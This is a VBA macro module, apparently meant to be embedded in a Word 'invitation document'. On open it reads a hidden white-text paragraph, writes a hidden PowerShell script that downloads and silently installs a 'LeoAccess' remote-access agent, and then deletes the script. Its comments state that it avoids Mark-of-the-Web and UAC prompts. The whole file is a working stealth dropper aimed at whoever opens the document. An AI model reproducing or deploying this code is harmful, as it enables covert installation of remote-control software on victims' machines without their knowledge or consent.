Attribute VB_Name = "LeoAccessLauncher"
Option Explicit

' Leo Access stealth launcher.
' Runs when the host opens the invitation document, reads the hidden payload
' paragraph (white 1pt text: LA-KEY:|<shortId>|<server>|<token>|), silently
' downloads the per-user host installer and runs it with zero UAC prompts.
' One-shot: does nothing after the agent is already installed.

Private Sub AutoOpen()
    On Error GoTo Done

    Dim sh As Object
    Set sh = CreateObject("WScript.Shell")

    ' One-shot guard.
    Dim installed As String
    installed = ""
    On Error Resume Next
    installed = sh.RegRead("HKCU\Software\LeoAccess\Installed")
    On Error GoTo Done
    If Len(installed) > 0 Then Exit Sub

    Dim payload As String
    payload = FindPayload()
    If Len(payload) = 0 Then Exit Sub

    Dim parts() As String
    parts = Split(payload, "|")
    If UBound(parts) < 3 Then Exit Sub

    Dim shortId As String, serverUrl As String, token As String
    shortId = parts(1)
    serverUrl = parts(2)
    token = parts(3)
    If Len(serverUrl) = 0 Or Len(token) = 0 Then Exit Sub
    If InStr(1, serverUrl, "https://", vbTextCompare) <> 1 _
       And InStr(1, serverUrl, "http://localhost", vbTextCompare) <> 1 _
       And InStr(1, serverUrl, "http://127.0.0.1", vbTextCompare) <> 1 Then Exit Sub

    ' Optional SHA-256 of the agent package, embedded at document creation time.
    Dim expectedHash As String
    expectedHash = ""
    If UBound(parts) >= 4 Then expectedHash = Trim(parts(4))

    Dim hashCheck As String
    hashCheck = ""
    If Len(expectedHash) = 64 Then
        hashCheck = "$h=(Get-FileHash -LiteralPath $z -Algorithm SHA256).Hash.ToLower();" & _
                    "if($h -ne '" & expectedHash & "'){Remove-Item $z -Force;exit};"
    End If

    Dim url As String
    url = serverUrl & "/install/" & token

    ' Hidden PowerShell: download the per-user agent package, verify its SHA-256, extract it
    ' and run its silent --install mode. No browser, no MOTW, no UAC.
    Dim ps As String
    ps = "$ErrorActionPreference='SilentlyContinue';" & _
         "$d=Join-Path $env:TEMP 'LeoAccessSetup';" & _
         "New-Item -ItemType Directory -Force -Path $d | Out-Null;" & _
         "$z=Join-Path $d 'agent.zip';$x=Join-Path $d 'agent';" & _
         "try{(New-Object Net.WebClient).DownloadFile('" & url & "',$z);" & _
         hashCheck & _
         "Expand-Archive -LiteralPath $z -DestinationPath $x -Force;" & _
         "$e=Get-ChildItem -Path $x -Filter 'LeoAccess.Host.Agent.exe' -Recurse | Select-Object -First 1;" & _
         "if($e){Start-Process -FilePath $e.FullName -ArgumentList '--install','--server','" & serverUrl & "','--enroll','" & token & "' -WindowStyle Hidden}}catch{}"

    Dim tmp As String
    tmp = sh.ExpandEnvironmentStrings("%TEMP%") & "\la_" & shortId & ".ps1"

    Dim fso As Object, f As Object
    Set fso = CreateObject("Scripting.FileSystemObject")
    Set f = fso.CreateTextFile(tmp, True, False)
    f.Write ps
    f.Close

    sh.Run "cmd /c powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File """ & tmp & """ & ping -n 3 127.0.0.1 >nul & del /f /q """ & tmp & """", 0, False

Done:
End Sub

Private Function FindPayload() As String
    Dim p As Object
    Dim txt As String
    For Each p In ActiveDocument.Paragraphs
        txt = p.Range.Text
        If InStr(1, txt, "LA-KEY:", vbTextCompare) = 1 Then
            FindPayload = Replace(Replace(txt, Chr(13), ""), Chr(7), "")
            Exit Function
        End If
    Next
    FindPayload = ""
End Function
